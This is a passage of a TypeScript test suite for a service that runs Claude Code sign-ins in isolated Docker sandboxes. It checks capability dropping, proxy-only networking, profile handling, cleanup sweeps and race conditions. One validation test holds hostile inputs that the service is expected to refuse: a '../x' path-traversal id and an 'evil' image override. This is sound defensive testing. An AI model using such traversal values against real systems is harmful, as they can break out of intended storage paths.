    async function leftovers(setup: { api: ReturnType<typeof createSandboxApi>; docker: FakeDocker }) {
        await setup.api.fillStandby();
        const keep = setup.api.standbyState()?.id;
        return [...setup.docker.containers.keys(), ...setup.docker.networks.keys(), ...setup.docker.volumes.keys()]
            .filter((name) => name.includes('-signin-'))
            .filter((name) => !keep || !name.includes(keep));
    }

    async function waitingForCode(signInMs?: number, change: Record<string, string> = {}) {
        const setup = signInDocker(change, signInMs);
        const created = await setup.api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE });
        expect(created).toMatchObject({ status: 201, body: { signInId: 'si-1', state: 'network-ready' } });
        const started = await setup.api.handle('POST', '/sign-ins/si-1/start', closed('si-1'));
        expect(started).toMatchObject({ status: 200, body: { state: 'starting' } });
        await expect
            .poll(async () => (await setup.api.handle('GET', '/sign-ins/si-1')).body.state)
            .toBe('awaiting-code');
        return setup;
    }

    it('is refused while subscription sandboxes are off, and takes only an id and a profile key', async () => {
        const { api } = await ready();
        expect(await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE })).toMatchObject({
            status: 400,
            body: { error: expect.stringContaining('Subscription sandboxes are off') },
        });
        const { api: onApi } = signInDocker();
        for (const body of [
            { signInId: 'si-1', profileKey: PROFILE, image: 'evil' },
            { signInId: 'si-1', profileKey: 'not-hex' },
            { signInId: '../x', profileKey: PROFILE },
            { signInId: 'selftest', profileKey: PROFILE },
        ]) {
            expect((await onApi.handle('POST', '/sign-ins', body)).status, JSON.stringify(body)).toBe(400);
        }
    });

    it('makes its sandbox with no profile and no credential; only the saver mounts the profile, offline', () => {
        const names = signInNames(NS, 'standby-abc', PROFILE);
        const spec = signInContainerSpec(config(on), names, {
            address: '10.213.0.2',
            user: 'standby',
            password: 'standby',
        });
        expect(spec.HostConfig).toMatchObject({
            Runtime: 'runsc',
            ReadonlyRootfs: true,
            CapDrop: ['ALL'],
            CapAdd: [],
            Privileged: false,
            SecurityOpt: ['no-new-privileges:true'],
            NetworkMode: `${NS}-signin-standby-abc`,
            Mounts: [
                {
                    Type: 'volume',
                    Source: `${NS}-signin-standby-abc`,
                    Target: '/var/lib/claude/profile',
                    ReadOnly: false,
                },
                { Type: 'bind', Source: SETTINGS, Target: '/etc/claude-code/managed-settings.json', ReadOnly: true },
            ],
        });
        expect(spec.User).toBe('1000:1000');
        expect(spec.Labels).toEqual({
            [LABELS.owner]: 'true',
            [LABELS.namespace]: NS,
            [LABELS.signIn]: 'standby-abc',
        });
        expect(spec.Env.filter((line: string) => line.startsWith('CLAUDE_CONFIG_DIR='))).toEqual([
            'CLAUDE_CONFIG_DIR=/var/lib/claude/profile',
        ]);
        expect(spec.Env).toContain('HTTPS_PROXY=http://standby:standby@10.213.0.2:3128');
        expect(JSON.stringify(spec)).not.toContain(PROFILE);
        expect(JSON.stringify(spec)).not.toContain('code-work');
        // The sign-in's credential reaches the login process only.
        expect(signInExecEnvironment({ address: '10.213.0.2', user: 'u', password: 'p'.repeat(43) })).toEqual([
            `HTTP_PROXY=http://u:${'p'.repeat(43)}@10.213.0.2:3128`,
            `HTTPS_PROXY=http://u:${'p'.repeat(43)}@10.213.0.2:3128`,
            `http_proxy=http://u:${'p'.repeat(43)}@10.213.0.2:3128`,
            `https_proxy=http://u:${'p'.repeat(43)}@10.213.0.2:3128`,
        ]);

        const saver = signInSaverSpec(config(on), names);
        expect(saver.name).toBe(`${NS}-signin-standby-abc-save`);
        expect(saver.HostConfig).toMatchObject({
            Runtime: 'runsc',
            ReadonlyRootfs: true,
            CapDrop: ['ALL'],
            NetworkMode: 'none',
            Mounts: [
                {
                    Type: 'volume',
                    Source: `${NS}-signin-standby-abc`,
                    Target: '/var/lib/claude/sign-in',
                    ReadOnly: true,
                },
                {
                    Type: 'volume',
                    Source: `${NS}-claude-profile-${PROFILE}`,
                    Target: '/var/lib/claude/profile',
                    ReadOnly: false,
                },
            ],
        });
        expect(saver.Labels).toEqual({
            [LABELS.owner]: 'true',
            [LABELS.namespace]: NS,
            [LABELS.signIn]: 'standby-abc',
            [LABELS.profile]: PROFILE,
        });
        expect(SIGN_IN_SAVE_ARGV).toEqual(['cp', '-a', '--', '/var/lib/claude/sign-in/.', '/var/lib/claude/profile/']);
    });

    it('takes only a credential with no registries and no tunnels beyond Anthropic’s', async () => {
        const { api, docker } = signInDocker();
        await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE });
        for (const claims of [
            { s: 'si-1', a: ['npm'], n: '10.213.0.0/28', e: 1, t: [] },
            { s: 'si-1', a: [], n: '10.213.0.0/28', e: 1, t: ['*'] },
            { s: 'si-1', a: [], n: '10.213.0.0/28', e: 1 },
            { s: 'si-2', a: [], n: '10.213.0.0/28', e: 1, t: [] },
        ]) {
            expect(
                (await api.handle('POST', '/sign-ins/si-1/start', credential(claims))).status,
                JSON.stringify(claims),
            ).toBe(400);
        }
        expect(docker.execs.filter((exec) => exec.options.Cmd.join(' ') === SIGN_IN_ARGV.join(' '))).toEqual([]);
    });

    it('shows the URL, writes the code once, and fails a wrong code cleanly', async () => {
        const setup = await waitingForCode();
        const { api, docker, written, logs } = setup;
        const view = await api.handle('GET', '/sign-ins/si-1');
        expect(view.body).toMatchObject({ signInId: 'si-1', state: 'awaiting-code', url: URL_SHOWN });
        // The login runs as Claude Code ships it, with stdin held open.
        const login = docker.execs.find((exec) => exec.options.Cmd[0] === 'claude');
        expect(login!.options).toMatchObject({ Cmd: SIGN_IN_ARGV, AttachStdin: true, User: '1000:1000', Tty: false });
        // With the sign-in's own proxy credential, given to the login only.
        expect(login!.options.Env).toEqual(
            expect.arrayContaining([
                expect.stringMatching(new RegExp(`^HTTPS_PROXY=http://${closed('si-1').proxyUser}:`)),
            ]),
        );
        // The profile is mounted only by the saver, which has no network.
        const mounting = [...docker.containers.values()].filter((entry) =>
            JSON.stringify(entry.spec.HostConfig.Mounts).includes(`claude-profile-${PROFILE}`),
        );
        expect(mounting.map((entry) => entry.spec.HostConfig.NetworkMode)).toEqual(['none']);
        expect(docker.volumes.get(`${NS}-claude-profile-${PROFILE}`)?.Labels?.[LABELS.profile]).toBe(PROFILE);
        expect(docker.volumes.has(`${NS}-claude-capture-${PROFILE}`)).toBe(false);
        // Not a session's: the reaper's listing doesn't show it.
        expect((await api.handle('GET', '/sandboxes')).body).toEqual({ sandboxes: [] });

        expect((await api.handle('POST', '/sign-ins/si-1/code', { code: 'two words' })).status).toBe(400);
        expect((await api.handle('POST', '/sign-ins/si-1/code', { code: 'wrong-code-0000#state' })).status).toBe(202);
        await expect.poll(async () => (await api.handle('GET', '/sign-ins/si-1')).body.state).toBe('failed');
        const failed = await api.handle('GET', '/sign-ins/si-1');
        expect(failed.body).toMatchObject({ error: { reason: 'code-rejected' } });
        expect(failed.body).not.toHaveProperty('url');
        expect(JSON.stringify(failed.body)).not.toContain('QQQQ');
        expect(written).toEqual(['wrong-code-0000#state\n']);
        expect((await api.handle('POST', '/sign-ins/si-1/code', { code: RIGHT })).status).toBe(409);
        // Its sandbox, saver, network and config volume are gone; the profile volume stays.
        await expect.poll(() => leftovers(setup)).toEqual([]);
        expect(docker.volumes.has(`${NS}-claude-profile-${PROFILE}`)).toBe(true);
        expect(logs.join('\n')).not.toMatch(/sk-ant-oat|wrong-code/);
        // Removing it off the proxy's network is not a cleanup failure.
        expect(logs.join('\n')).not.toMatch(/cleanup failed/);
    });

    it('signs in with the right code and reports only the email and plan', async () => {
        const setup = await waitingForCode();
        const { api, docker } = setup;
        await api.handle('POST', '/sign-ins/si-1/code', { code: RIGHT });
        await expect.poll(async () => (await api.handle('GET', '/sign-ins/si-1')).body.state).toBe('signed-in');
        // Saved into the profile by the saver before it counts as signed in.
        const saves = docker.execs.filter((exec) => exec.options.Cmd.join(' ') === SIGN_IN_SAVE_ARGV.join(' '));
        expect(saves).toHaveLength(1);
        expect(saves[0]!.options).toMatchObject({ User: '1000:1000', Env: [] });
        expect((await api.handle('GET', '/sign-ins/si-1')).body).toEqual({
            signInId: 'si-1',
            state: 'signed-in',
            account: { email: 'ada@example.com', plan: 'max' },
            expiresAt: expect.any(String),
        });
        await expect.poll(() => leftovers(setup)).toEqual([]);
    });

    it('expires after its limit and removes its sandbox, and refuses a second sign-in for the profile', async () => {
        const setup = await waitingForCode(300);
        const { api } = setup;
        expect((await api.handle('POST', '/sign-ins', { signInId: 'si-2', profileKey: PROFILE })).status).toBe(409);
        await expect
            .poll(async () => (await api.handle('GET', '/sign-ins/si-1')).body.state, { timeout: 3000 })
            .toBe('expired');
        await expect.poll(() => leftovers(setup)).toEqual([]);
    });

    it('sweeps what a previous process left, and nothing that isn’t a sign-in', async () => {
        const first = await waitingForCode();
        await first.api.fillStandby();
        expect(first.api.standbyState()).toBeDefined();
        // A new process over the same Docker: it holds neither si-1 nor the first's standby.
        const again = createSandboxApi({
            docker: first.docker,
            config: config({ ...on, CODING_SIGN_IN_STANDBY: 'off' }),
            log: () => {},
        });
        await again.handle('POST', '/sandboxes', { sessionId: 'sess-1', volumeKey: KEY, profileKey: PROFILE });
        expect(await again.sweepSignIns()).toBe(2);
        expect([...first.docker.networks.keys()]).toEqual([`${NS}-code-sess-1`]);
        expect(first.docker.containers.size).toBe(0);
        expect([...first.docker.volumes.keys()].filter((name) => name.includes('-signin-'))).toEqual([]);
        // The first process still holds it live: its own sweep leaves nothing to remove now.
        expect(await first.api.sweepSignIns()).toBe(0);
    });

    it('cancels on DELETE', async () => {
        const setup = await waitingForCode();
        const { api } = setup;
        expect(await api.handle('DELETE', '/sign-ins/si-1')).toEqual({ status: 200, body: { removed: true } });
        expect((await api.handle('GET', '/sign-ins/si-1')).body).toMatchObject({
            state: 'failed',
            error: { reason: 'canceled' },
        });
        expect(await leftovers(setup)).toEqual([]);
        // A removal already in progress elsewhere (the sweep's) is not a cleanup failure.
        const standby = setup.api.standbyState()!;
        setup.docker.removing.add(standby.names.container);
        expect((await setup.api.handle('POST', '/sign-ins', { signInId: 'si-2', profileKey: PROFILE })).status).toBe(
            201,
        );
        const calls = setup.docker.calls.length;
        await setup.api.handle('DELETE', '/sign-ins/si-2');
        expect(setup.docker.calls.slice(calls)).toContain(`removeContainer ${standby.names.container}`);
        expect(setup.docker.containers.has(standby.names.container)).toBe(true);
        expect(setup.logs.join('\n')).not.toMatch(/cleanup failed/);
    });

    it('reads a profile’s status with no network, and removes only that profile’s volumes', async () => {
        const { api, docker } = signInDocker();
        expect(await api.handle('POST', `/profiles/${PROFILE}/status`, {})).toEqual({
            status: 200,
            body: { loggedIn: false },
        });
        docker.volumes.set(`${NS}-claude-profile-${PROFILE}`, {
            Labels: { [LABELS.owner]: 'true', [LABELS.namespace]: NS, [LABELS.profile]: PROFILE },
        });
        docker.volumes.set(`${NS}-claude-capture-${PROFILE}`, {
            Labels: { [LABELS.owner]: 'true', [LABELS.namespace]: NS, [LABELS.profile]: PROFILE },
        });
        docker.probe = {
            stdout: JSON.stringify({
                loggedIn: true,
                authMethod: 'claude.ai',
                email: 'ada@example.com',
                subscriptionType: 'pro',
            }),
            exitCode: 0,
        };
        expect(await api.handle('POST', `/profiles/${PROFILE}/status`, {})).toEqual({
            status: 200,
            body: { loggedIn: true, email: 'ada@example.com', plan: 'pro' },
        });
        const read = [...docker.calls].reverse().find((call) => call.startsWith('createContainer'));
        expect(read).toMatch(new RegExp(`^createContainer ${NS}-signin-status-`));
        expect(docker.containers.size).toBe(0);

        // In use by a session: refused. (The canary's probe output again, for its self-test.)
        docker.probe = new FakeDocker().probe;
        expect(
            (await api.handle('POST', '/sandboxes', { sessionId: 'sess-1', volumeKey: KEY, profileKey: PROFILE })).body,
        ).toMatchObject({ state: 'network-ready' });
        expect((await api.handle('DELETE', `/profiles/${PROFILE}`)).status).toBe(409);
        await api.handle('DELETE', '/sandboxes/sess-1');
        // A volume of that name without this key's label is left alone.
        const other = 'e'.repeat(64);
        docker.volumes.set(`${NS}-claude-profile-${other}`, { Labels: { unrelated: 'yes' } });
        expect((await api.handle('DELETE', `/profiles/${other}`)).status).toBe(409);
        expect(docker.volumes.has(`${NS}-claude-profile-${other}`)).toBe(true);
        expect(await api.handle('DELETE', `/profiles/${PROFILE}`)).toEqual({
            status: 200,
            body: { removed: ['profile', 'capture'] },
        });
        expect(docker.volumes.has(`${NS}-claude-profile-${PROFILE}`)).toBe(false);
        expect(docker.volumes.has(`${NS}-claude-capture-${PROFILE}`)).toBe(false);
    });

    it('counts status reads under the ceiling and shares one read per profile', async () => {
        const { api, docker } = signInDocker({ CODING_SANDBOX_MAX: '2' });
        const OTHER = 'd'.repeat(64);
        const THIRD = 'f'.repeat(64);
        for (const key of [PROFILE, OTHER, THIRD]) {
            docker.volumes.set(`${NS}-claude-profile-${key}`, {
                Labels: { [LABELS.owner]: 'true', [LABELS.namespace]: NS, [LABELS.profile]: key },
            });
        }
        // The canary first (it reads the probe too), then what the status reads print.
        await api.runSelfTest();
        docker.probe = { stdout: JSON.stringify({ loggedIn: false, authMethod: 'none' }), exitCode: 1 };
        // Status reads that don't finish until released.
        let release!: () => void;
        const gate = new Promise<void>((resolve) => (release = resolve));
        const get = docker.getContainer.bind(docker);
        docker.getContainer = (name: string) => {
            const container = get(name);
            return name.includes('-signin-status-')
                ? {
                      ...container,
                      wait: async () => {
                          await gate;
                          return container.wait();
                      },
                  }
                : container;
        };
        const reading = () => [...docker.containers.keys()].filter((name) => name.includes('-signin-status-'));
        const same = Array.from({ length: 5 }, () => api.handle('POST', `/profiles/${PROFILE}/status`, {}));
        const other = api.handle('POST', `/profiles/${OTHER}/status`, {});
        // Five checks of one profile are one read; with another, the ceiling of two is full.
        await expect.poll(() => reading().length).toBe(2);
        expect((await api.handle('POST', `/profiles/${THIRD}/status`, {})).status).toBe(429);
        expect((await api.handle('POST', '/sign-ins', { signInId: 'si-9', profileKey: THIRD })).status).toBe(429);
        expect((await api.handle('POST', '/sandboxes', { sessionId: 'sess-9', volumeKey: KEY })).status).toBe(429);
        expect(reading()).toHaveLength(2);
        release();
        for (const answer of [...(await Promise.all(same)), await other]) {
            expect(answer).toEqual({ status: 200, body: { loggedIn: false } });
        }
        expect(reading()).toHaveLength(0);
        // Their places are given back.
        expect((await api.handle('POST', `/profiles/${THIRD}/status`, {})).status).toBe(200);
    });

    it('keeps one sign-in per profile when two creates race', async () => {
        const { api, docker } = signInDocker();
        const answers = await Promise.all(
            ['si-a', 'si-b', 'si-c'].map((signInId) =>
                api.handle('POST', '/sign-ins', { signInId, profileKey: PROFILE }),
            ),
        );
        expect(answers.map((answer) => answer.status).sort()).toEqual([201, 409, 409]);
        expect([...docker.networks.keys()].filter((name) => name.includes('-signin-'))).toHaveLength(1);
    });

    it('sweeps a previous process’s sign-ins at start even with subscriptions or sandboxes off', async () => {
        for (const off of [{}, { CODING_SANDBOX_IMAGE: '' }]) {
            const first = await waitingForCode();
            await first.api.fillStandby();
            expect(first.docker.containers.size).toBeGreaterThan(1);
            const logs: string[] = [];
            // Restarted without subscription sandboxes (or without sandboxes at all).
            mountCodingSandboxes(new Hono(), {
                docker: first.docker,
                env: env(off),
                namespace: NS,
                log: (line: string) => logs.push(line),
            });
            await expect.poll(() => first.docker.containers.size).toBe(0);
            expect([...first.docker.networks.keys()].filter((name) => name.includes('-signin-'))).toEqual([]);
            expect([...first.docker.volumes.keys()].filter((name) => name.includes('-signin-'))).toEqual([]);
            expect(logs.join('\n')).not.toMatch(/sweep failed/);
        }
    });

    it('cleans up a sign-in canceled while its sandbox is still being made, and again on a second DELETE', async () => {
        // No standby: the create makes the sandbox itself.
        const setup = signInDocker({ CODING_SIGN_IN_STANDBY: 'off' });
        const { api, docker } = setup;
        // The sandbox's container create held until released.
        let release!: () => void;
        const gate = new Promise<void>((resolve) => (release = resolve));
        const create = docker.createContainer.bind(docker);
        let name: string | undefined;
        let made: DockerJson | undefined;
        docker.createContainer = async (spec: DockerJson) => {
            const held = /-signin-standby-[a-z0-9]+$/.test(spec.name);
            if (held) {
                name = spec.name;
                await gate;
            }
            const answer = await create(spec);
            if (held) {
                made = docker.containers.get(spec.name);
            }
            return answer;
        };
        const creating = api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE });
        await expect.poll(() => name).toBeDefined();
        // Canceled mid-create: the cancel waits for the create's step, then removes what it made.
        const canceling = api.handle('DELETE', '/sign-ins/si-1');
        release();
        const [created, canceled] = await Promise.all([creating, canceling]);
        expect(created.status).toBe(409);
        expect(canceled).toEqual({ status: 200, body: { removed: true } });
        expect(made).toBeDefined();
        expect(await leftovers(setup)).toEqual([]);
        expect(docker.execs.filter((exec) => exec.options.Cmd.join(' ') === SIGN_IN_ARGV.join(' '))).toEqual([]);
        expect((await api.handle('GET', '/sign-ins/si-1')).body).toMatchObject({
            state: 'failed',
            error: { reason: 'canceled' },
        });
        // Something of it turning up late: a second DELETE removes it, not just the first's answer again.
        docker.containers.set(name!, made!);
        expect(await api.handle('DELETE', '/sign-ins/si-1')).toEqual({ status: 200, body: { removed: true } });
        expect(docker.containers.has(name!)).toBe(false);
        // The profile is free for the next one.
        expect((await api.handle('POST', '/sign-ins', { signInId: 'si-2', profileKey: PROFILE })).status).toBe(201);
    });

    it('claims the warm standby: a sign-in only launches the login, and a new standby is made', async () => {
        const setup = signInDocker();
        const { api, docker, logs } = setup;
        await api.runSelfTest();
        const standby = await api.fillStandby();
        expect(standby).toBeDefined();
        expect(standby!.id).toMatch(/^standby-[a-z0-9]{12}$/);
        // Made and started before anyone signs in, holding no profile and no credential.
        const entry = docker.containers.get(standby!.names.container);
        expect(entry.info.State.Running).toBe(true);
        expect(JSON.stringify(entry.spec)).not.toContain('claude-profile');
        expect(entry.spec.Labels[LABELS.profile]).toBeUndefined();
        expect(entry.spec.Env).toContain(`HTTPS_PROXY=http://standby:standby@${standby!.proxyAddress}:3128`);
        expect(docker.volumes.get(standby!.names.configVolume)?.Labels?.[LABELS.signIn]).toBe(standby!.id);

        const before = docker.calls.length;
        const created = await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE });
        expect(created).toEqual({
            status: 201,
            body: {
                signInId: 'si-1',
                state: 'network-ready',
                subnet: standby!.subnet,
                proxyAddress: `${standby!.proxyAddress}:3128`,
            },
        });
        // Nothing of the claimed sandbox is made again.
        expect(docker.calls.slice(before).filter((call) => call.includes(standby!.id))).toEqual([]);
        expect((await api.handle('POST', '/sign-ins/si-1/start', closed('si-1'))).status).toBe(200);
        await expect.poll(async () => (await api.handle('GET', '/sign-ins/si-1')).body.state).toBe('awaiting-code');
        // A new standby takes its place.
        const next = await api.fillStandby();
        expect(next?.id).toMatch(/^standby-/);
        expect(next?.id).not.toBe(standby!.id);
        // One line per phase, with elapsed milliseconds.
        const lines = logs.filter((line) => line.startsWith('coding-sandbox: sign-in si-1 '));
        const timed = (phase: string) => new RegExp(`^coding-sandbox: sign-in si-1 ${phase} \\+\\d+ ms \\(\\d+ ms\\)$`);
        for (const phase of [
            'self-test checked',
            `standby ${standby!.id} claimed`,
            'ready',
            'login launched',
            'url shown',
        ]) {
            expect(
                lines.some((line) => timed(phase).test(line)),
                phase,
            ).toBe(true);
        }
        // The profile can't be removed while it signs in.
        expect((await api.handle('DELETE', `/profiles/${PROFILE}`)).status).toBe(409);
    });

    /** Pauses the next inspection of one container until released. */
    function pauseInspect(docker: FakeDocker, container: string) {
        let release!: () => void;
        const gate = new Promise<void>((resolve) => (release = resolve));
        let paused = false;
        const get = docker.getContainer.bind(docker);
        docker.getContainer = (name: string) => {
            const found = get(name);
            if (name !== container || paused) {
                return found;
            }
            return {
                ...found,
                inspect: async () => {
                    paused = true;
                    await gate;
                    return found.inspect();
                },
            };
        };
        return { release, paused: () => paused };
    }

    it('keeps a claimed standby held when a sweep runs while the claim inspects it', async () => {
        const { api, docker } = signInDocker();
        await api.runSelfTest();
        const standby = (await api.fillStandby())!;
        const pause = pauseInspect(docker, standby.names.container);
        const creating = api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE });
        await expect.poll(() => pause.paused()).toBe(true);
        const sweeping = api.sweepSignIns();
        await new Promise((resolve) => setTimeout(resolve, 20));
        pause.release();
        expect((await creating).status).toBe(201);
        expect(await sweeping).toBe(0);
        expect(docker.containers.has(standby.names.container)).toBe(true);
        expect(docker.networks.has(standby.names.network)).toBe(true);
        expect((await api.handle('POST', '/sign-ins/si-1/start', closed('si-1'))).status).toBe(200);
    });

    it('lets a claim take the standby only after a sweep that is checking it has decided', async () => {
        const { api, docker } = signInDocker();
        await api.runSelfTest();
        const standby = (await api.fillStandby())!;
        const pause = pauseInspect(docker, standby.names.container);
        const sweeping = api.sweepSignIns();
        await expect.poll(() => pause.paused()).toBe(true);
        const creating = api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE });
        await new Promise((resolve) => setTimeout(resolve, 20));
        pause.release();
        expect(await sweeping).toBe(0);
        const created = await creating;
        expect(created.status).toBe(201);
        expect(created.body.subnet).toBe(standby.subnet);
        expect((await api.handle('POST', '/sign-ins/si-1/start', closed('si-1'))).status).toBe(200);
    });

    /** A canary that runs until released. */
    function holdCanary(docker: FakeDocker) {
        let release!: () => void;
        const gate = new Promise<void>((resolve) => (release = resolve));
        const get = docker.getContainer.bind(docker);
        docker.getContainer = (name: string) => {
            const found = get(name);
            return name.endsWith('-code-selftest')
                ? {
                      ...found,
                      wait: async () => {
                          await gate;
                          return found.wait();
                      },
                  }
                : found;
        };
        const canaries = () =>
            docker.calls.filter((call) => call.startsWith('createContainer') && call.endsWith('-code-selftest'));
        return { release, canaries };
    }

    it('refuses requests at once while the self-test has not passed at start, and runs one canary in the background', async () => {
        const { api, docker } = signInDocker({}, undefined, { selfTestWaitMs: 50 });
        const canary = holdCanary(docker);
        const started = Date.now();
        const answer = await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE });
        expect(answer.status).toBe(503);
        expect(answer.body).toMatchObject({ code: 'self_test_not_ready' });
        expect(Date.now() - started).toBeLessThan(2_000);
        expect((await api.handle('POST', '/sandboxes', { sessionId: 'sess-1', volumeKey: KEY })).status).toBe(503);
        await expect.poll(() => canary.canaries().length).toBe(1);
        canary.release();
        await expect.poll(() => api.selfTestState().ok).toBe(true);
        expect((await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE })).status).toBe(201);
        expect(canary.canaries()).toHaveLength(1);
    });

    it('refuses requests at once during the retries’ backoff, never waiting on the canary', async () => {
        let clock = 1_800_000_000_000;
        const { api, docker } = signInDocker({}, undefined, { selfTestWaitMs: 50, now: () => clock });
        const egress = docker.egress;
        docker.egress = undefined as unknown as DockerJson;
        expect((await api.runSelfTest()).ok).toBe(false);
        docker.egress = egress;
        const canary = holdCanary(docker);
        // Soon after the failure: refused, and no canary started for it.
        clock += 5_000;
        expect((await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE })).body).toMatchObject({
            code: 'self_test_not_ready',
        });
        expect(canary.canaries()).toHaveLength(0);
        // Long after it (61 s): still refused at once; a canary starts in the background.
        clock += 61_000;
        const started = Date.now();
        const answer = await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE });
        expect(answer.status).toBe(503);
        expect(Date.now() - started).toBeLessThan(2_000);
        await expect.poll(() => canary.canaries().length).toBe(1);
        canary.release();
        await expect.poll(() => api.selfTestState().ok).toBe(true);
        expect((await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE })).status).toBe(201);
    });

    it('lets a request wait briefly for a self-test that is finishing', async () => {
        const { api, docker } = signInDocker({}, undefined, { selfTestWaitMs: 2_000 });
        const canary = holdCanary(docker);
        setTimeout(() => canary.release(), 30);
        expect((await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE })).status).toBe(201);
    });

    it('counts the standby under the ceiling, and makes none when the ceiling is full', async () => {
        const { api, docker } = signInDocker({ CODING_SANDBOX_MAX: '1' });
        await api.runSelfTest();
        expect(await api.fillStandby()).toBeDefined();
        expect((await api.handle('POST', '/sandboxes', { sessionId: 'sess-9', volumeKey: KEY })).status).toBe(429);
        // A sign-in claims it: its place, so no new one fits.
        expect((await api.handle('POST', '/sign-ins', { signInId: 'si-1', profileKey: PROFILE })).status).toBe(201);
        expect(await api.fillStandby()).toBeUndefined();
        expect([...docker.networks.keys()].filter((name) => name.includes('-signin-'))).toHaveLength(1);
    });

    it('makes no standby when switched off, and signs in all the same', async () => {
        const setup = await waitingForCode(undefined, { CODING_SIGN_IN_STANDBY: 'off' });
        expect(await setup.api.fillStandby()).toBeUndefined();
        await setup.api.handle('POST', '/sign-ins/si-1/code', { code: RIGHT });
        await expect.poll(async () => (await setup.api.handle('GET', '/sign-ins/si-1')).body.state).toBe('signed-in');
        expect(await leftovers(setup)).toEqual([]);
        expect(setup.docker.containers.size).toBe(0);
    });

    it('fails a sign-in it couldn’t save, and replaces a standby that stopped', async () => {
        const setup = await waitingForCode();
        const { api, docker, logs } = setup;
        const status = docker.onExec;
        docker.onExec = (options, stdin) =>
            options.Cmd.join(' ') === SIGN_IN_SAVE_ARGV.join(' ') ? { exitCode: 1 } : status(options, stdin);
        await api.handle('POST', '/sign-ins/si-1/code', { code: RIGHT });
        await expect.poll(async () => (await api.handle('GET', '/sign-ins/si-1')).body.state).toBe('failed');
        expect((await api.handle('GET', '/sign-ins/si-1')).body).toMatchObject({ error: { reason: 'not-saved' } });
        expect((await api.handle('GET', '/sign-ins/si-1')).body).not.toHaveProperty('account');

        // The standby's container goes away: the sweep drops it and its leftovers, and a new one is made.
        const standby = await api.fillStandby();
        docker.containers.delete(standby!.names.container);
        expect(await api.sweepSignIns()).toBeGreaterThanOrEqual(1);
        expect(docker.networks.has(standby!.names.network)).toBe(false);
        expect(docker.volumes.has(standby!.names.configVolume)).toBe(false);
        expect(logs.join('\n')).toMatch(new RegExp(`sign-in ${standby!.id} was not running`));
        const next = await api.fillStandby();
        expect(next?.id).not.toBe(standby!.id);
        // One that stops between the sweeps is skipped by the claim, which makes its own.
        docker.containers.delete(next!.names.container);
        expect((await api.handle('POST', '/sign-ins', { signInId: 'si-2', profileKey: PROFILE })).status).toBe(201);
        expect(docker.networks.has(next!.names.network)).toBe(false);
    });

    it('removes a leftover self-test network the proxy already left, without a cleanup failure', async () => {
        const { docker, api, logs } = await ready();
        const names = sandboxNames(NS, 'selftest', 'f'.repeat(64));
        const name = names.network;
        await docker.createNetwork(
            networkSpec(config(), names, '10.213.0.0/28', { cpus: 0.5, memoryBytes: 256 * 1024 ** 2, pids: 128 }),
        );
        expect(docker.networks.get(name)?.Containers).toEqual({});
        expect((await api.runSelfTest()).ok).toBe(true);
        expect(docker.networks.has(name)).toBe(false);
        expect(logs.join('\n')).not.toMatch(/cleanup failed/);
    });

    it('retries a failed self-test at start until it passes, then makes the standby', async () => {
        vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout', 'setInterval', 'clearInterval'] });
        try {
            const docker = new FakeDocker();
            const egress = docker.egress;
            // The proxy starts after the supervisor, as on a fresh deploy.
            docker.egress = undefined as unknown as DockerJson;
            const logs: string[] = [];
            const api = mountCodingSandboxes(new Hono(), {
                docker,
                env: env(on),
                namespace: NS,
                log: (line: string) => logs.push(line),
            });
            await vi.advanceTimersByTimeAsync(0);
            expect(api.selfTestState().ok).toBe(false);
            docker.egress = egress;
            await vi.advanceTimersByTimeAsync(5_000);
            expect(api.selfTestState().ok).toBe(true);
            await vi.advanceTimersByTimeAsync(0);
            const standby = await api.fillStandby();
            expect(standby?.id).toMatch(/^standby-/);
            expect(docker.containers.get(standby!.names.container)?.info.State.Running).toBe(true);
            expect(logs.join('\n')).toMatch(/egress self-test passed/);
            expect(logs.join('\n')).not.toMatch(/cleanup failed/);
        } finally {
            vi.useRealTimers();
        }
    });

    it('removes a profile only after its status reads, and never lets a read make its volume', async () => {
        const { api, docker } = signInDocker();
        await api.runSelfTest();
        docker.probe = { stdout: JSON.stringify({ loggedIn: false, authMethod: 'none' }), exitCode: 1 };
        const volume = `${NS}-claude-profile-${PROFILE}`;
        docker.volumes.set(volume, {
            Labels: { [LABELS.owner]: 'true', [LABELS.namespace]: NS, [LABELS.profile]: PROFILE },
        });
        let release!: () => void;
        const gate = new Promise<void>((resolve) => (release = resolve));
        const get = docker.getContainer.bind(docker);
        docker.getContainer = (name: string) => {
            const container = get(name);
            return name.includes('-signin-status-')
                ? {
                      ...container,
                      wait: async () => {
                          await gate;
                          return container.wait();
                      },
                  }
                : container;
        };
        const reading = api.handle('POST', `/profiles/${PROFILE}/status`, {});
        await expect
            .poll(() => [...docker.containers.keys()].filter((name) => name.includes('-signin-status-')).length)
            .toBe(1);
        // The removal waits for the read: the volume is still there while it mounts it.
        let removed = false;
        const removing = api.handle('DELETE', `/profiles/${PROFILE}`).then((answer) => {
            removed = true;
            return answer;
        });
        await new Promise((resolve) => setTimeout(resolve, 30));
        expect(removed).toBe(false);
        expect(docker.volumes.has(volume)).toBe(true);
        release();
        expect(await reading).toEqual({ status: 200, body: { loggedIn: false } });
        expect(await removing).toEqual({ status: 200, body: { removed: ['profile'] } });
        expect(docker.volumes.has(volume)).toBe(false);
        // Read after the removal: signed out, with no container and no volume made by name.
        const before = docker.calls.length;
        expect(await api.handle('POST', `/profiles/${PROFILE}/status`, {})).toEqual({
            status: 200,
            body: { loggedIn: false },
        });
        expect(docker.calls.slice(before).filter((call) => call.startsWith('createContainer'))).toEqual([]);
        expect(docker.volumes.has(volume)).toBe(false);
    });

    it('reads the URL only from Claude’s hosts, and only the status fields it reports', () => {
        expect(signInUrlOf(`visit: ${URL_SHOWN}\n`)).toBe(URL_SHOWN);
